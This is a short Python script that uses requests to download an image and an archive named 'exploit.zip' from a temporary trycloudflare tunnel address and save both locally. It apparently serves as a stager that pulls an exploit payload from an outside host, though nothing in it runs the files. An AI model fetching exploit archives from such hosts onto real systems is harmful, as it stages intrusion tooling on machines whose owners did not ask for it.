import requests

url = "https://cloud-eggs-criminal-cameras.trycloudflare.com/images.jpeg"
r = requests.get(url,allow_redirects=True)
open("img.jpg","wb").write(r.content)


url = "https://cloud-eggs-criminal-cameras.trycloudflare.com/exploit.zip"
r = requests.get(url,allow_redirects=True)
open("exploit.zip","wb").write(r.content)